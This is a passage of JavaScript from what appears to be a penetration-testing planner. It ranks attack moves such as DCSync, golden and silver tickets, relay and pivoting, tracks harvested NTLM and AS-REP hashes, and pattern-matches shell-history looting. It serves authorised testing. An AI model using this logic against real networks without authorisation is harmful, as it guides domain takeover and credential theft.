  // but also a bare SSH key for ssh-key-login, which is core). ADCS is caught by the certipy tool + the
  // adcs.vulnerable gate instead. Likewise the id regex uses `shadow-cred`, not a bare `shadow`, so that
  // crack-shadow (cracking /etc/shadow - core OSCP) is not mistaken for the shadow-credentials attack.
  // Core PEN-200 / OSCP fundamentals (dcsync, bloodyad-acl, ad-acl-abuse, gmsa-read, gpo-abuse,
  // windows-service-dacl-abuse, smtp-open-relay) stay in core 'oscp'.
  var SCOPE_PLUS_FACTS = { 'adcs.vulnerable': 1, 'ad.coerced_auth': 1, 'ad.unconstrained': 1,
    'hash.krbtgt': 1, 'relay.success': 1 };
  var SCOPE_PLUS_ID_RE = /deleg|shadow-cred|rbcd|golden|silver|(?:ntlm|kerberos)-relay|relay-target|coerce|unconstrained|constrained/;
  function deriveScope(d) {
    if (d.scope) return d.scope;
    var id = String(d.id || '').toLowerCase();
    // Key the tool signal on the PRIMARY tool only - a secondary tool in the array (e.g. targetedKerberoast
    // listed alongside the standard GetUserSPNs Kerberoast) must not escalate an otherwise-core move.
    var primary = String((d.tool || (d.tools && d.tools[0]) || '')).toLowerCase();
    var reqAll = d.requires_all || [];
    var reqAny = d.requires_any || [];
    function hasGate(map) {
      return reqAll.some(function (g) { return map[g]; }) ||
        (reqAny.length > 0 && reqAny.every(function (g) { return map[g]; }));
    }
    if (SCOPE_BEYOND_IDS[id] || SCOPE_BEYOND_TOOLS[primary] || hasGate(SCOPE_BEYOND_FACTS)) return 'beyond';
    if (SCOPE_PLUS_ID_RE.test(id) || SCOPE_PLUS_TOOLS[primary] || hasGate(SCOPE_PLUS_FACTS)) return 'oscp+';
    return 'oscp';
  }
  function locusRank(l) { return l === 'R' ? 0 : (l === 'F' ? 1 : 2); }

  // ------------------------------------------------------------------ Action --
  function Action(d) {
    d = d || {};
    var cmds = d.commands || [];
    this.id = d.id;
    this.title = d.title || d.id;
    this.tool = d.tool || '';
    this.command = cmds.length ? cmds[0].run : (d.command || '');
    this.proves = d.proves || '';
    this.does_not_prove = d.does_not_prove || '';
    this.priority = parseInt(d.priority != null ? d.priority : 50, 10);
    this.phase = d.phase || '';
    this.autonomy = d.autonomy || '';
    this.requires_all = (d.requires_all || []).slice();
    this.requires_any = (d.requires_any || []).slice();
    if (this.id === 'bloodyad-acl') {
      ['ad.dc_candidate', 'ldap.reachable', 'port:389', 'service.ldap'].forEach(function (k) {
        if (this.requires_any.indexOf(k) < 0) this.requires_any.push(k);
      }, this);
    }
    this.credential_probe = d.credential_probe || null;
    this.obsoleted_by = (d.obsoleted_by || []).slice();
    this.deprioritize_when = (d.deprioritize_when || []).slice();
    this.produces = (d.produces || []).slice();
    this.hypothesis = d.hypothesis || '';
    this.tools = (d.tools || []).slice();
    this.os = (d.os || []).slice();
    this.report = d.report || null;
    this.refs = (d.refs || []).slice();
    this.commands = cmds.slice();
    this.field_notes = Array.isArray(d.field_notes) ? d.field_notes.slice() : null;
    if (this.field_notes && this.id) {
      OBOL.FIELD_NOTES = OBOL.FIELD_NOTES || {};
      OBOL.FIELD_NOTES[this.id] = this.field_notes.slice();
    }
    this.sequence = !!d.sequence;
    this.stepper = !!d.stepper;
    this.onhost_stepper = !!d.onhost_stepper;
    this.prefer_remote = !!d.prefer_remote;
    // Explore-vs-Exploit: a DIAGNOSTIC move is a high-information opener that
    // collapses the search tree (a service scan, an AD orient, an SMB-anon or
    // web-stack probe). In the opening (explore mode) these lead, as data rather
    // than a per-move weight. `eliminates` names the uncertainty it rules in/out
    // (authored metadata; the ranker tiebreak keys on the boolean).
    this.diagnostic = !!d.diagnostic;
    this.eliminates = (d.eliminates || []).slice();
    // Kill-chain role for the state-transition bonuses in nextActionsV2. Authored
    // as DATA so a bonus keys on the move's role, not a fragile `id === '...'`
    // string that silently stops matching if the move is ever renamed. Values:
    //   crack / crack_tgs / crack_asrep · dcsync · privesc_act · foothold_win ·
    //   root_flag_win / user_flag_win · loot_browse · gpp · kerberoast ·
    //   map_acl / map_graph / map_manual.
    this.transition = d.transition || '';
    // A generic, non-AD-specific fallback (host LPE / tunnel) that must not
    // leapfrog the AD attack chain on an un-mapped Domain Controller. Authored as
    // data so the anti-thrash rule keys on the role, not a hardcoded id list.
    this.dcDefer = !!d.dcDefer;
    // A "try-if-vulnerable" move (an unconfirmed named-vuln check, coerce/relay,
    // open-relay probe): minted as a gamble, it must not outrank an evidenced
    // next step. Authored as data in place of the old id-name regex so a move's
    // speculative status travels with it rather than depending on its id spelling.
    this.speculative = !!d.speculative;
    this.timeout = parseInt(d.timeout || 0, 10) || 0;
    this.locus = deriveLocus(d);   // 'R' remote/offline · 'F' one-shot on-host · 'I' interactive on-host
    this.scope = deriveScope(d);   // 'oscp' · 'oscp+' · 'beyond' (newcomer-safe lens)
  }

  Action.prototype.producedKinds = function () { return new Set(this.produces); };

  var GUIDED_SEQUENCE_IDS = {
    'pivot-ligolo': 1,
    'ligolo-tunnel-pivot': 1,
    'pivot-chisel-socks': 1,
    'dns-tunnel': 1
  };
  function isGuidedSequenceMove(action) {
    if (!action) return false;
    if (action.stepper) return true;
    return !!(action.sequence && GUIDED_SEQUENCE_IDS[action.id]);
  }

  var AUX_PRODUCED_RE = /^advice\.|^persistence\.|^listener\.|^tunnel\.|^enum\.deep$|^kerberos\.tickets$|^host\.kernel$|^host\.arch$|^host\.multihomed$/;
  var GENERIC_MULTI_KINDS = {
    'credential.available': 1, 'credential.plaintext': 1, 'credential.candidate': 1,
    'loot.files': 1, 'loot.material': 1, 'config.review': 1
  };
  var GENERIC_CRED_ONLY_KINDS = {
    'credential.available': 1, 'credential.plaintext': 1, 'credential.candidate': 1
  };

  function extractLoopbackDbPorts(factList) {
    var hasAccess = false, hasForward = false, hasWinFoothold = false, i, f, k;
    if (!Array.isArray(factList)) return null;
    for (i = 0; i < factList.length; i++) {
      f = factList[i];
      if (!f || (f.state && f.state !== 'supported')) continue;
      k = f.kind || '';
      if (k === 'foothold.linux' || k === 'foothold.windows' || k === 'pivot.ports') hasAccess = true;
      if (k === 'foothold.windows') hasWinFoothold = true;
      if (k === 'pivot.ports' || k === 'tunnel.socks' || k === 'tunnel.route' || k === 'pivot.active' || k === 'pivot.tunnel_active') hasForward = true;
    }
    if (!hasAccess) return null;
    var found = null;
    for (i = 0; i < factList.length; i++) {
      f = factList[i];
      if (!f || (f.state && f.state !== 'supported')) continue;
      k = f.kind || '';
      if (k !== 'scan.local.listeners' && k !== 'pivot.ports') continue;
      var allowDb = function (pn, isExplicitFwd) {
        if (pn === 5432) return isExplicitFwd || hasForward || k === 'pivot.ports';
        if (pn === 3306) return isExplicitFwd || hasForward || k === 'pivot.ports' || hasWinFoothold;
        return false;
      };
      var v = f.value || {};
      var arr = Array.isArray(v.ports) ? v.ports : [];
      for (var j = 0; j < arr.length; j++) {
        var pn = parseInt(arr[j] && typeof arr[j] === 'object' ? arr[j].port : arr[j], 10);
        if (allowDb(pn, false)) {
          if (!found) found = {};
          found[pn] = true;
        }
      }
      if (Array.isArray(v.forwards)) {
        for (var fw = 0; fw < v.forwards.length; fw++) {
          var fwo = v.forwards[fw] || {};
          var fwp = parseInt(fwo.rport || fwo.remotePort || fwo.port, 10);
          if (allowDb(fwp, true)) {
            if (!found) found = {};
            found[fwp] = true;
          }
        }
      }
      var sp = parseInt(v.port, 10);
      if (allowDb(sp, false)) {
        if (!found) found = {};
        found[sp] = true;
      }
    }
    return found;
  }

  function augmentProjectedKinds(facts, baseHave) {
    if (!baseHave || !facts) return baseHave;
    var out = baseHave, cloned = false;
    function ensureClone() {
      if (!cloned) {
        var c = {};
        for (var bk in baseHave) c[bk] = baseHave[bk];
        out = c;
        cloned = true;
      }
    }
    if ((baseHave['port:88'] || baseHave['ad.dc_candidate']) && !baseHave['kerberos.reachable']) {
      ensureClone();
      out['kerberos.reachable'] = 1;
    }
    if (baseHave['http.exposed'] || baseHave['web.exposed_artifact'] || baseHave['web.git_exposed']) {
      var expList = (typeof facts.values === 'function')
        ? (facts.values('http.exposed') || []).concat(facts.values('web.exposed_artifact') || [])
        : [];
      var sawGit = !!baseHave['web.git_exposed'], sawNonGitArtifact = false;
      for (var ei = 0; ei < expList.length; ei++) {
        var ev = expList[ei] || {};
        var epStr = String(ev.path || ev.url || (ev.paths && ev.paths[0]) || (ev.urls && ev.urls[0]) || (ev.files && ev.files[0]) || '');
        var isEmptySynthetic = !ev.kind && !epStr;
        var isGitVal = ev.kind === 'git' || /\.git(?:\/|$)/i.test(epStr) || isEmptySynthetic;
        if (isGitVal) sawGit = true;
        else if (ev.kind !== 'directory_listing') sawNonGitArtifact = true;
      }
      if (sawGit && !out['web.git_exposed']) { ensureClone(); out['web.git_exposed'] = 1; }
      if (sawNonGitArtifact && !out['web.non_git_artifact']) { ensureClone(); out['web.non_git_artifact'] = 1; }
    }
    if (baseHave['foothold.linux'] || baseHave['foothold.windows'] || baseHave['pivot.ports']) {
      var fl = (facts._resolvedContext && Array.isArray(facts._resolvedContext.allScopedFacts))
        ? facts._resolvedContext.allScopedFacts
        : (Array.isArray(facts.facts) ? facts.facts : null);
      var lbp = extractLoopbackDbPorts(fl);
      if (lbp) {
        if (lbp[3306] && (!out['port:3306'] || !out['service.mysql'])) {
          ensureClone();
          out['port:3306'] = 1;
          out['service.mysql'] = 1;
        }
        if (lbp[5432] && (!out['port:5432'] || !out['service.postgresql'])) {
          ensureClone();
          out['port:5432'] = 1;
          out['service.postgresql'] = 1;
        }
      }
    }
    if (baseHave['privesc.privileged_group'] && typeof facts.values === 'function') {
      var pgVals = facts.values('privesc.privileged_group') || [];
      var hasDnsAdm = pgVals.some(function (pg) {
        if (!pg) return false;
        if (/\bdnsadmins\b/i.test(String(pg.group || ''))) return true;
        return Array.isArray(pg.groups) && pg.groups.some(function (g) { return /\bdnsadmins\b/i.test(String(g)); });
      });
      if (hasDnsAdm && !out['privesc.dnsadmins']) {
        ensureClone();
        out['privesc.dnsadmins'] = 1;
      }
    }
    return out;
  }

  function hasUncrackedAsrep(facts) {
    if (!facts) return false;
    var list = (facts._resolvedContext && Array.isArray(facts._resolvedContext.allScopedFacts))
      ? facts._resolvedContext.allScopedFacts
      : (Array.isArray(facts.facts) ? facts.facts : []);
    var sawAsrep = false, asrepUsers = [], seenAsrepU = Object.create(null);
    var crackedUsers = Object.create(null), hasAnyCrackedAsrepMethod = false;
    function normPrincipal(raw) {
      var s = String(raw || '').trim();
      if (!s) return '';
      s = s.replace(/^.*\\/, '').split('@')[0].trim().toLowerCase();
      return s;
    }
    for (var i = 0; i < list.length; i++) {
      var f = list[i];
      if (!f || (f.state && f.state !== 'supported')) continue;
      var v = f.value || {};
      if (f.kind === 'hash.asrep') {
        sawAsrep = true;
        var uCandidates = [];
        if (v.user) uCandidates.push(v.user);
        if (v.principal) uCandidates.push(v.principal);
        if (Array.isArray(v.users)) {
          for (var ui = 0; ui < v.users.length; ui++) uCandidates.push(v.users[ui]);
        }
        var hList = Array.isArray(v.hashes) ? v.hashes : (v.hash ? [v.hash] : []);
        for (var hi = 0; hi < hList.length; hi++) {
          var hm = /\$krb5asrep\$(?:\d+\$)?\*?([^$:@\s]+)(?:[$@:][^\s]*)?/i.exec(String(hList[hi] || ''));
          if (hm && hm[1]) uCandidates.push(hm[1]);
        }
        for (var ci = 0; ci < uCandidates.length; ci++) {
          var nu = normPrincipal(uCandidates[ci]);
          if (nu && !seenAsrepU[nu]) {
            seenAsrepU[nu] = 1;
            asrepUsers.push(nu);
          }
        }
      } else if (f.kind === 'credential.available' || f.kind === 'credential.plaintext') {
        var hasSecret = !!(v.password || v.secret);
        var cu = normPrincipal(v.user || v.username || v.principal);
        if (hasSecret && cu) crackedUsers[cu] = 1;
        var meth = String(v.method || '').toLowerCase();
        var ht = String(v.hash_type || '').toLowerCase();
        if (hasSecret && (meth.indexOf('crack') >= 0 || meth.indexOf('hashcat') >= 0 || meth.indexOf('john') >= 0) && (!ht || ht === 'asrep' || ht === 'krb5asrep')) {
          hasAnyCrackedAsrepMethod = true;
        }
      }
    }
    if (!sawAsrep) return false;
    if (asrepUsers.length > 0) {
      for (var aui = 0; aui < asrepUsers.length; aui++) {
        if (!crackedUsers[asrepUsers[aui]]) return true;
      }
      return false;
    }
    return !hasAnyCrackedAsrepMethod && Object.keys(crackedUsers).length === 0;
  }

  function normNtlmHex(rawHash) {
    if (root.OBOL && root.OBOL.facts && typeof root.OBOL.facts.normNtHash === 'function') {
      var n = root.OBOL.facts.normNtHash(rawHash);
      if (n && !/^aad3b435b51404ee/i.test(n)) return n;
      return '';
    }
    var s = String(rawHash == null ? '' : rawHash).trim().toLowerCase();
    if (/^[0-9a-f]{32}:[0-9a-f]{32}$/.test(s)) s = s.slice(33);
    if (!/^[0-9a-f]{32}$/.test(s) || s === '31d6cfe0d16ae931b73c59d7e0c089c0' || /^aad3b435b51404ee/i.test(s)) return '';
    return s;
  }

  var _ntCleartextMemo = Object.create(null), _ntCleartextMemoCount = 0;
  function cachedNtHashFromCleartext(pw) {
    if (!pw || !root.OBOL || !root.OBOL.facts || typeof root.OBOL.facts.ntHashFromCleartext !== 'function') return '';
    if (Object.prototype.hasOwnProperty.call(_ntCleartextMemo, pw)) return _ntCleartextMemo[pw];
    var h = normNtlmHex(root.OBOL.facts.ntHashFromCleartext(pw));
    if (_ntCleartextMemoCount < 2048) {
      _ntCleartextMemo[pw] = h;
      _ntCleartextMemoCount++;
    }
    return h;
  }

  function collectUncrackedNtlmHashes(facts) {
    var empty = { hashes: [], entries: [], hasConcreteNtlmInput: false, domains: [] };
    if (!facts) return empty;
    var list = (facts._resolvedContext && Array.isArray(facts._resolvedContext.allScopedFacts))
      ? facts._resolvedContext.allScopedFacts
      : (Array.isArray(facts.facts) ? facts.facts : []);
    function normBareU(raw) {
      return String(raw || '').trim().replace(/^.*\\/, '').split('@')[0].trim().toLowerCase();
    }
    function isNoiseOrMachineAccount(u) {
      if (!u) return false;
      var s = String(u).trim();
      return /\$$/.test(s) || /^(?:guest|defaultaccount|wdagutilityaccount|krbtgt|system|local service|network service)$/i.test(normBareU(s));
    }
    var crackedHashes = Object.create(null);
    var crackedMethodUsers = Object.create(null);
    var i, f, v;
    for (i = 0; i < list.length; i++) {
      f = list[i];
      if (!f || (f.state && f.state !== 'supported')) continue;
      if (!/^(?:credential\.(?:available|plaintext|password|validated)|db\.creds)$/.test(f.kind || '')) continue;
      v = f.value || {};
      var pw = String(v.password || v.secret || '').trim();
      var rawNtPair = v.nthash || v.hash || '';
      if (pw) {
        var derived = cachedNtHashFromCleartext(pw);
        if (derived) crackedHashes[derived] = 1;
      }
      if (pw && rawNtPair) {
        var explicitNt = normNtlmHex(rawNtPair);
        if (explicitNt) crackedHashes[explicitNt] = 1;
      }
      var mth = String(v.method || v.via || '').toLowerCase();
      var ht = String(v.hash_type || '').toLowerCase();
      var bu = normBareU(v.user || v.username || v.principal);
      if (pw && bu && (mth.indexOf('crack') >= 0 || mth.indexOf('hashcat') >= 0 || mth.indexOf('john') >= 0) && (!ht || ht === 'ntlm' || ht === 'hashcat')) {
        crackedMethodUsers[bu] = 1;
      }
    }
    var hashes = [], entries = [], seenHash = Object.create(null), seenDom = Object.create(null), domains = [];
    var hasConcreteNtlmInput = false;
    for (i = 0; i < list.length; i++) {
      f = list[i];
      if (!f || (f.state && f.state !== 'supported')) continue;
      if (f.kind !== 'hash.ntlm' && f.kind !== 'credential.ntlm_hash') continue;
      v = f.value || {};
      var fScope = String(f.scope || '');
      var scopeDom = (fScope.indexOf('domain:') === 0 && fScope !== 'domain:domain') ? fScope.slice(7).trim().toLowerCase().replace(/\.$/, '') : '';
      var fDom = String(v.domain || scopeDom || '').trim().toLowerCase().replace(/\.$/, '');
      if (v.nthash || v.nt || v.hash || v.user || v.username || (Array.isArray(v.entries) && v.entries.length) || (Array.isArray(v.hashes) && v.hashes.length)) {
        hasConcreteNtlmInput = true;
      }
      var rowList = [];
      if (Array.isArray(v.entries)) {
        for (var ei = 0; ei < v.entries.length; ei++) {
          if (v.entries[ei]) rowList.push(v.entries[ei]);
        }
      }
      if (Array.isArray(v.hashes)) {
        for (var hi = 0; hi < v.hashes.length; hi++) {
          var hItem = v.hashes[hi];
          if (typeof hItem === 'string') rowList.push({ hash: hItem, user: v.user || '', domain: fDom });
          else if (hItem && typeof hItem === 'object') rowList.push(hItem);
        }
      }
      if (!rowList.length && (v.nthash || v.nt || v.hash)) rowList.push(v);
      for (var ri = 0; ri < rowList.length; ri++) {
        var row = rowList[ri] || {};
        var rUser = String(row.user || row.username || v.user || v.username || '').trim();
        if (isNoiseOrMachineAccount(rUser)) continue;
        var nt = normNtlmHex(row.nthash || row.nt || row.hash || '');
        if (!nt) continue;
        if (crackedHashes[nt]) continue;
        var rBare = normBareU(rUser);
        if (rBare && crackedMethodUsers[rBare]) continue;
        var rDom = String(row.domain || fDom || '').trim().toLowerCase().replace(/\.$/, '');
        if (rDom && rDom !== 'workgroup' && rDom !== 'domain' && !seenDom[rDom]) {
          seenDom[rDom] = 1;
          domains.push(rDom);
        }
        if (!seenHash[nt]) {
          seenHash[nt] = 1;
          hashes.push(nt);
          entries.push({ user: rUser, domain: rDom, nthash: nt, scope: fScope });
        }
      }
    }
    return { hashes: hashes, entries: entries, hasConcreteNtlmInput: hasConcreteNtlmInput, domains: domains };
  }

  function isCrackNtlmMootByRootedAdDomain(facts, ntInfoOpt) {
    var rc = facts && facts._resolvedContext;
    var eng = rc && rc.engagement;
    if (!eng || !Array.isArray(eng.targets) || eng.targets.length < 2) return false;
    if (!root.OBOL || !root.OBOL.store || typeof root.OBOL.store.factSetForTarget !== 'function') return false;
    var ntInfo = ntInfoOpt || collectUncrackedNtlmHashes(facts);
    if (!ntInfo.entries.length) return false;
    var allEntriesScopedToAdDomain = ntInfo.entries.every(function (e) {
      return !!(e.domain && e.domain.indexOf('.') > 0) || (e.scope && e.scope.indexOf('domain:') === 0);
    });
    var rcDom = String((rc && rc.targetDomain) || '').trim().toLowerCase().replace(/\.$/, '');
    var hashDomains = ntInfo.domains.length ? ntInfo.domains : ((rcDom && rcDom.indexOf('.') > 0) ? [rcDom] : []);
    if (!hashDomains.length || !allEntriesScopedToAdDomain) return false;
    for (var di = 0; di < hashDomains.length; di++) {
      var domKey = hashDomains[di];
      var domShort = domKey.split('.')[0];
      var domTargets = eng.targets.filter(function (t) {
        if (!t) return false;
        var tIp = t.ip || t.id;
        if (!tIp) return false;
        if (t.domain && String(t.domain).trim().toLowerCase().replace(/\.$/, '') === domKey) return true;
        var tf = root.OBOL.store.factSetForTarget(tIp);
        if (!tf || !tf.has || tf.has('host.workgroup')) return false;
        var domVals = (tf.values ? tf.values('ad.domain_known').concat(tf.values('host.domain'), tf.values('ad.dc_candidate')) : []);
        return domVals.some(function (dv) {
          var d = String((dv && (dv.domain || dv.name)) || '').trim().toLowerCase().replace(/\.$/, '');
          return d && (d === domKey || d === domShort);
        });
      });
      if (!domTargets.length) return false;
      var allDomRooted = domTargets.every(function (t) {
        var tf = root.OBOL.store.factSetForTarget(t.ip || t.id);
        return !!(tf && tf.has && (tf.has('objective.root_flag') || tf.has('host.system_flag_sweep_complete') || tf.has('host.root_flag_sweep_complete')));
      });
      if (!allDomRooted) return false;
    }

    return true;
  }

  function getDegradedNmapState(facts) {
    if (!facts) return { degraded: false, quickRecovered: false, value: null };
    var vals = typeof facts.values === 'function' ? (facts.values('scan.nmap.degraded') || []) : [];
    if (!vals.length && Array.isArray(facts.facts)) {
      for (var i = 0; i < facts.facts.length; i++) {
        var f = facts.facts[i];
        if (f && f.state === 'supported' && f.kind === 'scan.nmap.degraded') vals.push(f.value || {});
      }
    }
    if (!vals.length) return { degraded: false, quickRecovered: false, value: null };
    var v = vals[0] || {};
    return { degraded: true, quickRecovered: !!v.quickRecovered, value: v };
  }

  function hasUnauthenticatedCert(facts) {
    if (!facts) return false;
    var list = (facts._resolvedContext && Array.isArray(facts._resolvedContext.allScopedFacts))
      ? facts._resolvedContext.allScopedFacts
      : (Array.isArray(facts.facts) ? facts.facts : []);
    var sawCert = false, certUsers = [], seenCertU = Object.create(null);
    var authedUsers = Object.create(null), hasCertDerivedAuth = false;
    function normU(raw) {
      var s = String(raw || '').trim();
      if (!s) return '';
      s = s.replace(/^CN=/i, '').replace(/,.*$/, '').replace(/^.*\\/, '').split('@')[0].trim().toLowerCase();
      return s;
    }
    for (var i = 0; i < list.length; i++) {
      var f = list[i];
      if (!f || (f.state && f.state !== 'supported')) continue;
      var v = f.value || {};
      if (f.kind === 'credential.certificate') {
        sawCert = true;
        var cu = normU(v.user || v.upn || v.principal || v.subject || v.account);
        if (cu && !seenCertU[cu]) {
          seenCertU[cu] = 1;
          certUsers.push(cu);
        }
      } else if (f.kind === 'credential.available' || f.kind === 'credential.validated' || f.kind === 'kerberos.tickets' || /\.authenticated$/.test(f.kind || '')) {
        var au = normU(v.user || v.username || v.principal || v.impersonate);
        var hasAuthMat = f.kind === 'credential.validated' || f.kind === 'kerberos.tickets' || /\.authenticated$/.test(f.kind || '') || !!(v.nthash || v.hash || v.password || v.secret);
        if (au && hasAuthMat) authedUsers[au] = 1;
        var srcStr = String(v.method || v.via || v.tool || f.source || '').toLowerCase();
        if (hasAuthMat && /certipy|pkinit|gettgtpkinit|certificate/.test(srcStr)) hasCertDerivedAuth = true;
      }
    }
    if (!sawCert) return false;
    if (certUsers.length > 0) {
      for (var cui = 0; cui < certUsers.length; cui++) {
        if (!authedUsers[certUsers[cui]]) return true;
      }
      return false;
    }
    return !hasCertDerivedAuth;
  }

  function canUseFastHave(facts, preHave) {
    return !!(preHave && facts && root.OBOL && root.OBOL.facts && root.OBOL.facts.FactSet
      && facts.has === root.OBOL.facts.FactSet.prototype.has
      && facts.kinds === root.OBOL.facts.FactSet.prototype.kinds);
  }
  var _resolvedFactsCache = typeof WeakMap === 'function' ? new WeakMap() : null;
  function getResolvedFactsMemo(facts) {
    if (!_resolvedFactsCache || !facts || !facts._resolvedContext || !Array.isArray(facts.facts)) return null;
    if (!(root.OBOL && root.OBOL.facts && root.OBOL.facts.FactSet
      && facts.has === root.OBOL.facts.FactSet.prototype.has
      && facts.kinds === root.OBOL.facts.FactSet.prototype.kinds)) return null;
    var fLen = facts.facts.length;
    var scLen = Array.isArray(facts.state_changed) ? facts.state_changed.length : 0;
    var eng = facts._resolvedContext.engagement;
    var aLen = (eng && Array.isArray(eng.activities)) ? eng.activities.length : -1;
    var entry = _resolvedFactsCache.get(facts);
    if (!entry || entry.fLen !== fLen || entry.scLen !== scLen || entry.aLen !== aLen) {
      var proj = (scLen === 0 && facts._projBase && Array.isArray(facts._projBase.facts) && facts._projBase.facts.length === fLen)
        ? facts._projBase : null;
      var projMemo = proj ? _resolvedFactsCache.get(proj) : null;
      if (proj && (!projMemo || projMemo.fLen !== fLen)) {
        projMemo = {
          fLen: fLen,
          have: augmentProjectedKinds(proj, proj.kinds()),
          fam: hostOsFamily(proj)
        };
        _resolvedFactsCache.set(proj, projMemo);
      }
      entry = {
        fLen: fLen,
        scLen: scLen,
        aLen: aLen,
        have: projMemo ? projMemo.have : augmentProjectedKinds(facts, facts.kinds()),
        fam: projMemo ? projMemo.fam : hostOsFamily(facts),
        elig: new WeakMap(),
        settled: new WeakMap()
      };
      _resolvedFactsCache.set(facts, entry);
    }
    return entry;
  }

  function actionMayMatchCompletedActivity(action, facts) {
    var rc = facts && facts._resolvedContext;
    var frameInfos = rc && rc._frame && rc._frame.retirableActInfos;
    if (Array.isArray(frameInfos)) {
      if (!frameInfos.length) return false;
      var fMeta = v2GetActionMeta(action);
      var fPrefixes = fMeta.cmdPrefixes;
      var fWildcard = fMeta.cmdPrefixWildcard;
      for (var fi = 0; fi < frameInfos.length; fi++) {
        var info = frameInfos[fi];
        if (info.actionId === action.id) return true;
        if (fWildcard) return true;
        if (!fPrefixes.length) continue;
        var iHay = info.hay;
        for (var fpi = 0; fpi < fPrefixes.length; fpi++) {
          if (iHay.indexOf(fPrefixes[fpi]) >= 0) return true;
        }
      }
      return false;
    }
    var eng = rc && rc.engagement;
    if (!eng || !Array.isArray(eng.activities)) return true;
    var acts = eng.activities;
    if (!acts.length) return false;
    var meta = v2GetActionMeta(action);
    var prefixes = meta.cmdPrefixes;
    var wildcard = meta.cmdPrefixWildcard;
    for (var ai = 0; ai < acts.length; ai++) {
      var act = acts[ai];
      if (!act) continue;
      var ao = act.outcome;
      if (!ao) continue;
      if (!ao.retireCommand && !(ao.kind === 'success' && /(?:^|\s)--host\b/i.test(act.command || ''))) continue;
      if ((act.action_id || act.actionId) === action.id) return true;
      if (wildcard) return true;
      if (!prefixes.length) continue;
      var hay = (String(act.command || '') + '\n' + String(act.dispatch || '') + '\n' + (Array.isArray(act.sequenceCommands) ? act.sequenceCommands.join('\n') : '')).toLowerCase();
      for (var pi = 0; pi < prefixes.length; pi++) {
        if (hay.indexOf(prefixes[pi]) >= 0) return true;
      }
    }
    return false;
  }

  function hasLiveNtdsDump(facts, fastHave) {
    if (facts && typeof facts.values === 'function') {
      var ntdsVals = facts.values('loot.ntds') || [];
      if (ntdsVals.length) {
        var hasNonBackup = ntdsVals.some(function (v) { return !(v && (v.local_backup || v.offline)); });
        if (hasNonBackup) return true;
        return !!(facts.has && (facts.has('ad.domain_control') || facts.has('access.admin') || facts.has('access.system') || facts.has('persistence.domain')));
      }
    }
    return fastHave ? !!fastHave['loot.ntds'] : !!(facts && typeof facts.has === 'function' && facts.has('loot.ntds'));
  }

  Action.prototype.settled = function (facts, preHave) {
    if (!facts) return false;
    var rMemo = !facts._checkingCredPool ? getResolvedFactsMemo(facts) : null;
    var sigBase = 0;
    if (rMemo) {
      sigBase = v2GetActionMeta(this).cacheKey;
      var cachedS = rMemo.settled.get(this);
      if (cachedS === sigBase + 2) return true;
      if (cachedS === sigBase + 1) return false;
    }
    var res = this._settledImpl(facts, rMemo ? rMemo.have : preHave);
    if (rMemo) rMemo.settled.set(this, sigBase + (res ? 2 : 1));
    return res;
  };

  function ligoloAwaitingKernelRoute(facts, engOpt, targetOpt) {
    var ligEng = engOpt
      || (facts && facts._resolvedContext && facts._resolvedContext.engagement)
      || (root.OBOL && root.OBOL.store && typeof root.OBOL.store.active === 'function' ? root.OBOL.store.active() : null);
    if (!ligEng || !Array.isArray(ligEng.activities)) return false;
    var ligTgt = targetOpt
      || (facts && facts.context && facts.context.target)
      || (facts && facts._resolvedContext && facts._resolvedContext.target)
      || '';
    var ligActs = ligEng.activities.filter(function (a) {
      if (!a) return false;
      var aTgt = a.target || (/^host:/.test(a.scope || '') ? a.scope.slice(5) : '');
      if (ligTgt && aTgt && aTgt !== ligTgt) return false;
      var blob = String(a.command || '') + '\n' + String(a.dispatch || '') + '\n' + String(a.output || a.stdout || '');
      return a.action_id === 'pivot-ligolo' || a.actionId === 'pivot-ligolo' || /\b(?:ligolo|Starting tunnel|Tunnel started|Agent joined|ip\s+route\s+(?:add|replace|show)[^\n]*\bdev\s+ligolo|obol:fact:pivot_active)\b/i.test(blob);
    });
    if (!ligActs.length) return false;
    return !ligActs.some(function (a) {
      var cmdS = String(a.command || '') + '\n' + String(a.dispatch || '');
      var outS = String(a.output || a.stdout || '');
      return /\bip\s+route\s+(?:add|replace|show)\b[^\n]*\bdev\s+ligolo\b/i.test(cmdS)
        || /\b\d{1,3}(?:\.\d{1,3}){3}\/\d{1,2}\b[^\r\n]*\b(?:dev\s+ligolo|scope\s+link)\b/i.test(outS)
        || /\[Tunnel\] Interface ligolo is UP|\broute added\b|\bobol:fact:pivot_active\b/i.test(outS);
    });
  }

  function hasCompletedPostProofSweep(facts) {
    if (!facts || typeof facts.has !== 'function') return false;
    if (facts.has('host.post_proof_sweep_complete')) return true;
    if (isTargetDomainController(facts) && facts.has('loot.ntds')) return true;
    var eng = (facts._resolvedContext && facts._resolvedContext.engagement)
      || (root.OBOL && root.OBOL.store && typeof root.OBOL.store.active === 'function' ? root.OBOL.store.active() : null);
    var tgtIp = (facts.context && facts.context.target) || (facts._resolvedContext && facts._resolvedContext.target) || '';
    var hasAdminState = !!(facts.has('access.admin') || facts.has('access.system') || facts.has('access.root') || facts.has('objective.root_flag'));
    if (hasAdminState && eng && Array.isArray(eng.activities) && eng.activities.length > 0) {
      return eng.activities.some(function (a) {
        if (!a) return false;
        var aTgt = a.target || (/^host:/.test(a.scope || '') ? a.scope.slice(5) : '');
        if (tgtIp && aTgt && aTgt !== tgtIp) return false;
        var ok = a.outcome && a.outcome.kind;
        if (ok === 'environment-error' || ok === 'parser-error' || ok === 'rejected' || ok === 'authorization-denied') return false;
        var aid = a.action_id || a.actionId || '';
        if (aid === 'post-proof-loot-sweep') return true;
        var cmd = String(a.command || a.dispatch || '');
        if (/Remove-Item[^\r\n]*ConsoleHost_history/i.test(cmd)) return false;
        return /ConsoleHost_history\.txt|-M\s+powershell_history|\.(?:bash|zsh|ash)_history/i.test(cmd);
      });
    }
    return false;
  }

  Action.prototype._settledImpl = function (facts, preHave) {
    var action = this;
    var fastH = canUseFastHave(facts, preHave) ? preHave : null;
    var allScoped = (facts._resolvedContext && Array.isArray(facts._resolvedContext.allScopedFacts))
      ? facts._resolvedContext.allScopedFacts : null;
    function valsOf(kind) {
      if (allScoped) {
        return allScoped.filter(function (f) { return f && f.state === 'supported' && f.kind === kind && f.value; }).map(function (f) { return f.value; });
      }
      return facts.values ? (facts.values(kind) || []) : [];
    }
    var applicable = null;
    function getApplicable() {
      if (applicable !== null) return applicable;
      applicable = [];
      if (facts._resolvedContext && actionBlockedByInvariantGate(action, facts, fastH)) return applicable;
      (action.commands || []).forEach(function (cmd, index) {
        var commandFacts = facts.forAction ? facts.forAction(action, cmd) : facts;
